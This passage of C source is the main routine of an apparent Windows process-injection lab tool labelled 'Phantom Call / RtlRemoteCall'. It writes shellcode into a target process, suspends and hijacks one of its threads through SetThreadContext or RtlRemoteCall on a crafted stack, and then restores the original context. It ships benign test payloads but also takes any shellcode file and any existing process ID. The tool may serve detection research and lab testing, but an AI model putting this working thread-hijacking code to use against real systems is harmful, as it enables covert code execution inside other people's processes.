        } else if (strcmp(argv[i], "--thread-id") == 0 && i + 1 < argc) {
            target_tid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--rwx") == 0) {
            use_rwx = 1;
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    load_dynamic_apis();

    if (victim_mode_arg) {
        return run_victim(victim_wait, victim_mode);
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] Technique 5: Phantom Call / RtlRemoteCall "
           "(crafted remote x64 stack + SetThreadContext -> NtContinue / RtlRemoteCall)\n");
    printf("[*] required precondition: target has an accessible, non-suspended, "
           "non-terminated hijackable thread; requires THREAD_GET_CONTEXT | "
           "THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME and matching ntdll build "
           "for remote NtContinue\n");
    if (hijack_mode == HIJACK_MODE_RTLREMOTECALL) {
        if (!g_pRtlRemoteCall) {
            fprintf(stderr, "[-] ntdll!RtlRemoteCall is not available in the injector's ntdll\n");
            return 1;
        }
        printf("[*] mode: rtlremotecall (target must not have Control Flow Guard enforced; "
               "RtlRemoteCall fails with STATUS_NOT_SUPPORTED on CFG-enforced targets)\n");
    } else {
        printf("[*] mode: phantom (attacker-crafted remote x64 call frame with 16-byte "
               "aligned call boundary, 32-byte shadow space, stack args, safe return)\n");
    }

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' (try print_message, create_temp_file, exit_error)\n",
                    payload_name);
            return 2;
        }
    }
    printf("[+] payload: %s (%lu bytes)\n", sc_source, (unsigned long)sc_size);

    /* Obtain a target PID. By default spawn our own benign victim process. */
    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, victim_mode, &pi)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu tid=%lu mode=%ls\n",
               (unsigned long)target_pid, (unsigned long)pi.dwThreadId,
               victim_mode_name(victim_mode));
        if (victim_mode == VICTIM_MODE_THREADS) {
            printf("[*] lab victim precondition: --victim-mode threads creates an extra idle "
                   "worker thread named procinj-hijack-worker (test harness only, not a generic real target)\n");
        } else {
            printf("[*] lab victim precondition: --victim-mode sleep sleeps the main thread "
                   "(test harness only, not a generic real target)\n");
        }
        Sleep(150); /* let the victim finish loader/thread initialization */
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");
    if (!spawned) {
        printf("[*] real target: --pid %lu; a suitable suspendable thread must already exist "
               "(select with --thread-id TID)\n", (unsigned long)target_pid);
        printf("[*] required access: PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ and "
               "THREAD_GET_CONTEXT|THREAD_SET_CONTEXT|THREAD_SUSPEND_RESUME\n");
    }

    /* 1. OpenProcess (note: PROCESS_CREATE_THREAD is not requested). */
    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (no PROCESS_CREATE_THREAD)\n");

    /* Resolve remote ntdll!NtContinue for restoration. */
    if (!resolve_remote_ntdll_export(target_pid, "NtContinue", &remote_ntcontinue)) {
        goto cleanup;
    }

    /* 2. Select target thread and validate suspendability. */
    if (target_tid != 0) {
        if (!add_thread(&threads, target_tid, 1)) {
            fprintf(stderr, "[-] target thread selection failed: tid=%lu is missing, terminated, "
                    "suspended, or not accessible\n", (unsigned long)target_tid);
            goto cleanup;
        }
        target = &threads.items[0];
        printf("[+] target thread: ");
        print_thread_info(target);
        printf(" (explicit --thread-id, validated non-terminated/non-suspended)\n");
    } else if (spawned && victim_mode == VICTIM_MODE_THREADS) {
        collect_process_threads(target_pid, &threads);
        for (i = 0; i < threads.count; i++) {
            if (threads.items[i].desc[0] != L'\0' &&
                wcsstr(threads.items[i].desc, L"procinj-hijack-worker") != NULL) {
                target = &threads.items[i];
                break;
            }
        }
        if (!target) {
            for (i = 0; i < threads.count; i++) {
                if (threads.items[i].tid != pi.dwThreadId) {
                    target = &threads.items[i];
                    break;
                }
            }
        }
        if (!target) {
            fprintf(stderr, "[-] precondition not met: spawned victim has no extra worker thread "
                    "to hijack\n");
            goto cleanup;
        }
        printf("[+] target thread: ");
        print_thread_info(target);
        printf(" (spawned victim worker thread)\n");
    } else if (spawned) {
        collect_process_threads(target_pid, &threads);
        for (i = 0; i < threads.count; i++) {
            if (threads.items[i].tid == pi.dwThreadId) {
                target = &threads.items[i];
                break;
            }
        }
        if (!target && threads.count > 0) {
            target = &threads.items[0];
        }
        if (!target) {
            fprintf(stderr, "[-] precondition not met: no usable thread found in spawned victim\n");
            goto cleanup;
        }
        printf("[+] target thread: ");
        print_thread_info(target);
        printf(" (spawned victim main thread)\n");
    } else {
        if (collect_process_threads(target_pid, &threads) == 0) {
            fprintf(stderr, "[-] precondition not met: no usable non-suspended, non-terminated "
                    "threads found in pid %lu\n", (unsigned long)target_pid);
            goto cleanup;
        }
        printf("[*] thread candidates in pid %lu:\n", (unsigned long)target_pid);
        for (i = 0; i < threads.count; i++) {
            printf("      ");
            print_thread_info(&threads.items[i]);
            printf("\n");
        }
        target = &threads.items[0];
        printf("[+] target thread: ");
        print_thread_info(target);
        printf(" (first usable candidate)\n");
        printf("[*] remote thread safety cannot be proven; use --thread-id TID to choose a known "
               "idle/waiting thread\n");
    }
    h_thread = target->handle;
    target_thread_id = target->tid;

    /* 3. Stage shellcode and supporting remote buffers. */
    remote_sc = VirtualAllocEx(h_proc, NULL, sc_size,
                               MEM_COMMIT | MEM_RESERVE,
                               use_rwx ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE);
    if (!remote_sc) {
        fprintf(stderr, "[-] VirtualAllocEx(shellcode) failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    printf("[+] VirtualAllocEx shellcode: 0x%p (%lu bytes, %s)\n", remote_sc,
           (unsigned long)sc_size, use_rwx ? "RWX" : "RW");

    if (!WriteProcessMemory(h_proc, remote_sc, sc, sc_size, &written) ||
        written != sc_size) {
        fprintf(stderr, "[-] WriteProcessMemory(shellcode) failed (error %lu, wrote %lu/%lu)\n",
                GetLastError(), (unsigned long)written, (unsigned long)sc_size);
        goto cleanup;
    }
    printf("[+] WriteProcessMemory shellcode: %lu/%lu bytes\n",
           (unsigned long)written, (unsigned long)sc_size);

    if (!use_rwx) {
        if (!VirtualProtectEx(h_proc, remote_sc, sc_size,
                              PAGE_EXECUTE_READ, &old_protect)) {
            fprintf(stderr, "[-] VirtualProtectEx(shellcode) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        printf("[+] VirtualProtectEx shellcode: RW -> RX\n");
    }

    remote_stack = VirtualAllocEx(h_proc, NULL, REMOTE_STACK_SIZE,
                                  MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote_stack) {
        fprintf(stderr, "[-] VirtualAllocEx(stack) failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    printf("[+] VirtualAllocEx crafted stack: 0x%p (%lu bytes, RW)\n", remote_stack,
           (unsigned long)REMOTE_STACK_SIZE);

    remote_stub = VirtualAllocEx(h_proc, NULL, STUB_BLOCK_SIZE,
                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote_stub) {
        fprintf(stderr, "[-] VirtualAllocEx(stub) failed (error %lu)\n", GetLastError());
        goto cleanup;
    }

    if (hijack_mode == HIJACK_MODE_PHANTOM) {
        BYTE stub_block[STUB_BLOCK_SIZE];
        BYTE frame[0x30];
        ULONGLONG stack_base = (ULONGLONG)(ULONG_PTR)remote_stack;
        ULONGLONG stack_end  = (stack_base + REMOTE_STACK_SIZE) & ~(ULONGLONG)0xF;
        ULONG_PTR callsite_addr = (ULONG_PTR)remote_stub;
        ULONG_PTR restore_addr  = (ULONG_PTR)remote_stub + RESTORE_STUB_OFFSET;
        size_t callsite_len;
        size_t restore_len;

        /* call_rsp is the 16-byte-aligned call boundary; the stub's `call`
         * pushes the return address at call_rsp-8, so the payload enters with
         * RSP = call_rsp-8 (RSP % 16 == 8) and shadow space at [call_rsp..]. */
        call_rsp   = stack_end - 0x100; /* 16-byte aligned */
        callee_rsp = call_rsp - 8;

        remote_ctx = VirtualAllocEx(h_proc, NULL, sizeof(CONTEXT) + 0x40,
                                    MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!remote_ctx) {
            fprintf(stderr, "[-] VirtualAllocEx(context) failed (error %lu)\n", GetLastError());
            goto cleanup;
        }
        remote_marker = (LPVOID)((BYTE *)remote_ctx + ((sizeof(CONTEXT) + 15) & ~(size_t)15));
        printf("[+] VirtualAllocEx context: 0x%p (saved CONTEXT), marker=0x%p\n",
               remote_ctx, remote_marker);

        ZeroMemory(stub_block, sizeof(stub_block));
        callsite_len = build_phantom_callsite(stub_block, (ULONG_PTR)remote_sc, restore_addr);
        restore_len = build_restore_stub(stub_block + RESTORE_STUB_OFFSET,
                                         (ULONG_PTR)remote_marker,
                                         (ULONG_PTR)remote_ctx,
                                         remote_ntcontinue);
        if (!WriteProcessMemory(h_proc, remote_stub, stub_block,
                                sizeof(stub_block), &written) ||
            written != sizeof(stub_block)) {
            fprintf(stderr, "[-] WriteProcessMemory(stub) failed (error %lu, wrote %lu/%lu)\n",
                    GetLastError(), (unsigned long)written, (unsigned long)sizeof(stub_block));
            goto cleanup;
        }
        if (!VirtualProtectEx(h_proc, remote_stub, STUB_BLOCK_SIZE,
                              PAGE_EXECUTE_READ, &old_protect)) {
            fprintf(stderr, "[-] VirtualProtectEx(stub) failed (error %lu)\n", GetLastError());
            goto cleanup;
        }
        printf("[+] phantom callsite stub: 0x%p (%lu bytes) -> call payload 0x%p\n",
               (void *)callsite_addr, (unsigned long)callsite_len, remote_sc);
        printf("[+] phantom restore stub: 0x%p (%lu bytes, RW -> RX) -> NtContinue(0x%p)\n",
               (void *)restore_addr, (unsigned long)restore_len,
               (void *)(ULONG_PTR)remote_ntcontinue);

        /* [call_rsp+0x00..0x20) = 32-byte shadow space; [call_rsp+0x20] and
         * [call_rsp+0x28] = 5th/6th stack arguments as seen by the payload
         * (callee RSP = call_rsp-8, so stack args start at callee RSP+0x28). */
        ZeroMemory(frame, sizeof(frame));
        put_u64le(frame, 0x20, 5);
        put_u64le(frame, 0x28, 6);
        if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)call_rsp,
                                frame, sizeof(frame), &written) ||
            written != sizeof(frame)) {
            fprintf(stderr, "[-] WriteProcessMemory(call frame) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        printf("[+] crafted x64 call frame: call_rsp=0x%p (16-byte aligned), "
               "callee entry RSP=0x%p (RSP%%16==8)\n",
               (void *)(ULONG_PTR)call_rsp, (void *)(ULONG_PTR)callee_rsp);
        printf("[+] frame: shadow=[0x%p,0x%p) zeroed; stack args [0x%p]=5 [0x%p]=6; "
               "reg args RCX=1 RDX=2 R8=3 R9=4\n",
               (void *)(ULONG_PTR)call_rsp,
               (void *)(ULONG_PTR)(call_rsp + 0x20),
               (void *)(ULONG_PTR)(call_rsp + 0x20),
               (void *)(ULONG_PTR)(call_rsp + 0x28));
    } else {
        BYTE stub_block[STUB_BLOCK_SIZE];
        BYTE frame[0x30];
        ULONGLONG stack_base = (ULONGLONG)(ULONG_PTR)remote_stack;
        ULONGLONG stack_end  = (stack_base + REMOTE_STACK_SIZE) & ~(ULONGLONG)0xF;
        size_t callsite_len;

        /* Leave 0x80 bytes above RSP for the 32-byte shadow space and stack
         * arguments; the payload grows the stack downward. */
        stack_top = stack_end - 0x80;
        call_rsp = stack_top; /* 16-byte aligned call boundary for the stub */
        callee_rsp = stack_top - 8;

        if (rcb_size > 0x600) {
            fprintf(stderr, "[-] internal error: RtlRemoteCall buffer too large (%lu)\n",
                    (unsigned long)rcb_size);
            goto cleanup;
        }

        remote_callbuf = VirtualAllocEx(h_proc, NULL, 0x1000,
                                        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!remote_callbuf) {
            fprintf(stderr, "[-] VirtualAllocEx(rtlremotecall buffer) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        remote_marker = (LPVOID)((BYTE *)remote_callbuf + rcb_marker_off);
        printf("[+] VirtualAllocEx rtlremotecall buffer: 0x%p (CONTEXT=0x%lx NtContinue=0x%lx "
               "func=0x%lx stack=0x%lx args=0x%lx marker=0x%lx)\n",
               remote_callbuf, (unsigned long)rcb_ctx_off, (unsigned long)rcb_ntcont_off,
               (unsigned long)rcb_func_off, (unsigned long)rcb_stack_off,
               (unsigned long)rcb_arg1_off, (unsigned long)rcb_marker_off);

        ZeroMemory(stub_block, sizeof(stub_block));
        callsite_len = build_rtlremotecall_callsite(stub_block,
                                                    (ULONG_PTR)remote_callbuf,
                                                    (ULONG_PTR)remote_marker,
                                                    rcb_stack_off,
                                                    rcb_arg1_off, rcb_arg2_off,
                                                    rcb_arg3_off, rcb_arg4_off,
                                                    rcb_func_off, rcb_ntcont_off);
        if (!WriteProcessMemory(h_proc, remote_stub, stub_block,
                                sizeof(stub_block), &written) ||
            written != sizeof(stub_block)) {
            fprintf(stderr, "[-] WriteProcessMemory(RtlRemoteCall callsite) failed "
                    "(error %lu, wrote %lu/%lu)\n",
                    GetLastError(), (unsigned long)written, (unsigned long)sizeof(stub_block));
            goto cleanup;
        }
        if (!VirtualProtectEx(h_proc, remote_stub, STUB_BLOCK_SIZE,
                              PAGE_EXECUTE_READ, &old_protect)) {
            fprintf(stderr, "[-] VirtualProtectEx(RtlRemoteCall callsite) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        printf("[+] RtlRemoteCall callsite stub: 0x%p (%lu bytes, RW -> RX); R12=&buffer -> "
               "switch RSP, load args/func, call payload, marker, NtContinue\n",
               remote_stub, (unsigned long)callsite_len);

        ZeroMemory(frame, sizeof(frame));
        put_u64le(frame, 0x20, 5);
        put_u64le(frame, 0x28, 6);
        if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)stack_top,
                                frame, sizeof(frame), &written) ||
            written != sizeof(frame)) {
            fprintf(stderr, "[-] WriteProcessMemory(rtlremotecall frame) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        printf("[+] crafted stack: stack_top/call_rsp=0x%p (16-byte aligned), callee entry "
               "RSP=0x%p (RSP%%16==8); shadow=[0x%p,0x%p); stack args [0x%p]=5 [0x%p]=6\n",
               (void *)(ULONG_PTR)stack_top, (void *)(ULONG_PTR)callee_rsp,
               (void *)(ULONG_PTR)stack_top, (void *)(ULONG_PTR)(stack_top + 0x20),
               (void *)(ULONG_PTR)(stack_top + 0x20),
               (void *)(ULONG_PTR)(stack_top + 0x28));
    }

    /* 4. Suspend target thread and capture the original context. */
    prev_suspend = SuspendThread(h_thread);
    if (prev_suspend == (DWORD)-1) {
        fprintf(stderr, "[-] SuspendThread(tid=%lu) failed (error %lu)\n",
                (unsigned long)target_thread_id, GetLastError());
        goto cleanup;
    }
    printf("[+] SuspendThread: tid=%lu previous suspend count=%lu\n",
           (unsigned long)target_thread_id, (unsigned long)prev_suspend);
    if (prev_suspend != 0) {
        fprintf(stderr, "[-] target thread was already suspended (count=%lu); refusing to hijack\n",
                (unsigned long)prev_suspend);
        ResumeThread(h_thread); /* undo our increment */
        safe_to_free = 1;
        goto cleanup;
    }
    suspended = 1;

    ZeroMemory(&orig_ctx, sizeof(orig_ctx));
    orig_ctx.ContextFlags = CONTEXT_ALL;
    if (!GetThreadContext(h_thread, &orig_ctx)) {
        DWORD err = GetLastError();
        ZeroMemory(&orig_ctx, sizeof(orig_ctx));
        orig_ctx.ContextFlags = CONTEXT_FULL;
        if (!GetThreadContext(h_thread, &orig_ctx)) {
            fprintf(stderr, "[-] GetThreadContext(tid=%lu) failed (error %lu, fallback error %lu)\n",
                    (unsigned long)target_thread_id, (unsigned long)err, GetLastError());
            goto cleanup;
        }
        printf("[*] GetThreadContext(CONTEXT_ALL) failed (error %lu); captured CONTEXT_FULL\n",
               (unsigned long)err);
    } else {
        printf("[+] GetThreadContext: CONTEXT_ALL captured\n");
    }
    orig_valid = 1;
    printf("[+] original context: RIP=0x%p RSP=0x%p EFLAGS=0x%lx\n",
           (void *)(ULONG_PTR)orig_ctx.Rip, (void *)(ULONG_PTR)orig_ctx.Rsp,
           (unsigned long)orig_ctx.EFlags);

    if (hijack_mode == HIJACK_MODE_PHANTOM) {
        if (!WriteProcessMemory(h_proc, remote_ctx, &orig_ctx, sizeof(orig_ctx), &written) ||
            written != sizeof(orig_ctx)) {
            fprintf(stderr, "[-] WriteProcessMemory(original CONTEXT) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        printf("[+] wrote original CONTEXT to 0x%p (%lu bytes) for NtContinue restore\n",
               remote_ctx, (unsigned long)sizeof(orig_ctx));

        hijack_ctx = orig_ctx;
        hijack_ctx.Rip = (DWORD64)(ULONG_PTR)remote_stub;
        hijack_ctx.Rsp = (DWORD64)call_rsp;
        hijack_ctx.Rcx = 1;
        hijack_ctx.Rdx = 2;
        hijack_ctx.R8  = 3;
        hijack_ctx.R9  = 4;

        if (!SetThreadContext(h_thread, &hijack_ctx)) {
            fprintf(stderr, "[-] SetThreadContext(tid=%lu) failed (error %lu)\n",
                    (unsigned long)target_thread_id, GetLastError());
            goto cleanup;
        }
        printf("[+] SetThreadContext phantom call: RIP 0x%p -> 0x%p (callsite), "
               "RSP 0x%p -> 0x%p (call boundary), RCX=1 RDX=2 R8=3 R9=4\n",
               (void *)(ULONG_PTR)orig_ctx.Rip, remote_stub,
               (void *)(ULONG_PTR)orig_ctx.Rsp, (void *)(ULONG_PTR)call_rsp);
    } else {
        BYTE rcb[0x600];
        PULONG_PTR args;
        NTSTATUS status;

        ZeroMemory(rcb, sizeof(rcb));
        memcpy(rcb + rcb_ctx_off, &orig_ctx, sizeof(orig_ctx));
        put_u64le(rcb, rcb_ntcont_off, remote_ntcontinue);
        put_u64le(rcb, rcb_func_off, (ULONG_PTR)remote_sc);
        put_u64le(rcb, rcb_stack_off, stack_top);
        put_u64le(rcb, rcb_arg1_off, 1);
        put_u64le(rcb, rcb_arg2_off, 2);
        put_u64le(rcb, rcb_arg3_off, 3);
        put_u64le(rcb, rcb_arg4_off, 4);
        put_u64le(rcb, rcb_arg5_off, 5);
        put_u64le(rcb, rcb_arg6_off, 6);
        put_u64le(rcb, rcb_marker_off, 0);

        if (!WriteProcessMemory(h_proc, remote_callbuf, rcb, rcb_size, &written) ||
            written != rcb_size) {
            fprintf(stderr, "[-] WriteProcessMemory(rtlremotecall buffer) failed "
                    "(error %lu, wrote %lu/%lu)\n",
                    GetLastError(), (unsigned long)written, (unsigned long)rcb_size);
            goto cleanup;
        }
        printf("[+] wrote rtlremotecall buffer to 0x%p (%lu bytes): restoreContext, "
               "NtContinue=0x%p, func=0x%p, stack=0x%p, args=1..6\n",
               remote_callbuf, (unsigned long)rcb_size,
               (void *)(ULONG_PTR)remote_ntcontinue, remote_sc,
               (void *)(ULONG_PTR)stack_top);

        args = (PULONG_PTR)malloc(sizeof(ULONG_PTR));
        if (!args) {
            fprintf(stderr, "[-] out of memory for RtlRemoteCall argument\n");
            goto cleanup;
        }
        args[0] = (ULONG_PTR)remote_callbuf;
        status = g_pRtlRemoteCall(h_proc, h_thread, remote_stub, 1, args,
                                  TRUE, TRUE);
        free(args);
        printf("[+] RtlRemoteCall(Process=0x%p, Thread=0x%p, CallSite=0x%p, ArgumentCount=1, "
               "PassContext=TRUE, AlreadySuspended=TRUE) -> status=0x%08lx\n",
               (void *)h_proc, (void *)h_thread, remote_stub,
               (unsigned long)(ULONG)status);
        if (!NT_SUCCESS(status)) {
            if ((ULONG)status == 0xC0000002UL) {
                fprintf(stderr, "[-] RtlRemoteCall unsupported: target has Control Flow Guard "
                        "enforced (LdrControlFlowGuardEnforced); use --mode phantom\n");
            } else if ((ULONG)status == 0xC000000DUL) {
                fprintf(stderr, "[-] RtlRemoteCall rejected ArgumentCount (must be <= 4)\n");
            } else {
                fprintf(stderr, "[-] RtlRemoteCall failed (status 0x%08lx)\n",
                        (unsigned long)(ULONG)status);
            }
            goto cleanup;
        }
        printf("[+] RtlRemoteCall set thread context: R12=&buffer 0x%p, RIP=0x%p; "
               "thread left suspended (AlreadySuspended=TRUE)\n",
               remote_callbuf, remote_stub);
    }

    prev_resume = ResumeThread(h_thread);
    if (prev_resume == (DWORD)-1) {
        fprintf(stderr, "[-] ResumeThread(tid=%lu) failed (error %lu)\n",
                (unsigned long)target_thread_id, GetLastError());
        goto cleanup;
    }
    resumed = 1;
    printf("[+] ResumeThread: tid=%lu previous suspend count=%lu\n",
           (unsigned long)target_thread_id, (unsigned long)prev_resume);

    /* 5. Wait for payload completion / restore path or process exit. */
    if (result_check && strcmp(result_check, "exit_error") == 0) {
        wait_res = WaitForSingleObject(h_proc, timeout_ms);
        if (wait_res == WAIT_TIMEOUT) {
            fprintf(stderr, "[-] target did not execute exit_error payload within %lu ms "
                    "(precondition may be missing: target thread may be unsuitable/blocked)\n",
                    (unsigned long)timeout_ms);
            goto cleanup;
        }
        if (wait_res != WAIT_OBJECT_0) {
            fprintf(stderr, "[-] WaitForSingleObject failed (result %lu, error %lu)\n",
                    (unsigned long)wait_res, GetLastError());
            goto cleanup;
        }
        process_exited = 1;
        GetExitCodeProcess(h_proc, &process_code);
        printf("[+] target process exited, exit code=%lu\n", (unsigned long)process_code);
        if (process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %lu\n",
                    (unsigned long)process_code);
            goto cleanup;
        }
        printf("[+] verified target terminated by phantom call payload with exit code 42\n");
    } else {
        int exited_during_wait = 0;
        if (!wait_for_completion_marker(h_proc, remote_marker, timeout_ms,
                                        &exited_during_wait)) {
            if (exited_during_wait) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
                fprintf(stderr, "[-] target process exited before shellcode completion marker "
                        "(exit code %lu)\n", (unsigned long)process_code);
            } else {
                fprintf(stderr, "[-] shellcode did not complete within %lu ms "
                        "(precondition may be missing or target thread could not run the payload; "
                        "try --thread-id TID for a known idle/waiting thread)\n",
                        (unsigned long)timeout_ms);
            }
            goto cleanup;
        }
        printf("[+] restore path ran: completion marker 0x%08lx written; NtContinue restoring "
               "original context\n", (unsigned long)COMPLETION_MARKER);

        /* Give NtContinue time to restore the context before freeing the
         * remote CONTEXT/stack/stub/shellcode allocations. */
        Sleep(RESTORE_SETTLE_MS);
        safe_to_free = 1;

        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited during restore settle, exit code=%lu\n",
                   (unsigned long)process_code);
        } else {
            printf("[+] target process still running; original context restored\n");
        }

        if (result_check && strcmp(result_check, "create_temp_file") == 0) {
            WCHAR path[MAX_PATH + 64];
            char path_ascii[MAX_PATH + 128];
            if (build_temp_file_path(path, sizeof(path) / sizeof(path[0]), target_pid) &&
                GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
                wide_to_narrow(path, path_ascii, sizeof(path_ascii));
                printf("[+] verified temp file created: %s\n", path_ascii);
            } else {
                fprintf(stderr, "[-] expected temp file not found for pid %lu\n",
                        (unsigned long)target_pid);
                goto cleanup;
            }
        } else if (result_check && strcmp(result_check, "print_message") == 0) {
            if (spawned) {
                printf("[+] print_message executed (output appears on inherited stdout)\n");
            } else {
                printf("[*] print_message executed on existing --pid target; delivery is not "
                       "remotely verifiable (use create_temp_file to verify)\n");
            }
        } else {
            printf("[+] shellcode executed and returned via restore path\n");
        }
    }

    rc = 0;

cleanup:
    /* If the thread is still suspended, undo our hijack before resuming it. */
    if (h_thread && suspended && !resumed) {
        if (orig_valid) {
            if (SetThreadContext(h_thread, &orig_ctx)) {
                printf("[*] restored original thread context before resume\n");
            } else {
                fprintf(stderr, "[-] failed to restore original thread context (error %lu)\n",
                        GetLastError());
            }
        }
        if (ResumeThread(h_thread) != (DWORD)-1) {
            printf("[*] resumed suspended thread after aborting hijack\n");
            safe_to_free = 1;
        } else {
            fprintf(stderr, "[-] ResumeThread during cleanup failed (error %lu)\n", GetLastError());
        }
    }

    if (h_proc && !process_exited) {
        if (safe_to_free) {
            if (remote_sc) {
                VirtualFreeEx(h_proc, remote_sc, 0, MEM_RELEASE);
            }
            if (remote_ctx) {
                VirtualFreeEx(h_proc, remote_ctx, 0, MEM_RELEASE);
            }
            if (remote_callbuf) {
                VirtualFreeEx(h_proc, remote_callbuf, 0, MEM_RELEASE);
            }
            if (remote_stack) {
                VirtualFreeEx(h_proc, remote_stack, 0, MEM_RELEASE);
            }
            if (remote_stub) {
                VirtualFreeEx(h_proc, remote_stub, 0, MEM_RELEASE);
            }
            printf("[+] cleanup: remote allocations freed\n");
        } else if (remote_sc || remote_ctx || remote_callbuf || remote_stack || remote_stub) {
            printf("[*] cleanup: leaving remote allocations in target "
                   "(hijacked thread may still reference them)\n");
        }
    }
    free_thread_set(&threads);
    if (h_proc) CloseHandle(h_proc);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            printf("[*] cleanup: terminating spawned victim pid=%lu\n",
                   (unsigned long)target_pid);
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned && pi.hThread) {
        CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (!spawned) {
        printf("[*] cleanup: handles closed; existing target left running with original "
               "thread context restored\n");
    }

    if (sc_owned) {
        free((void *)sc);
    }

    return rc;
}
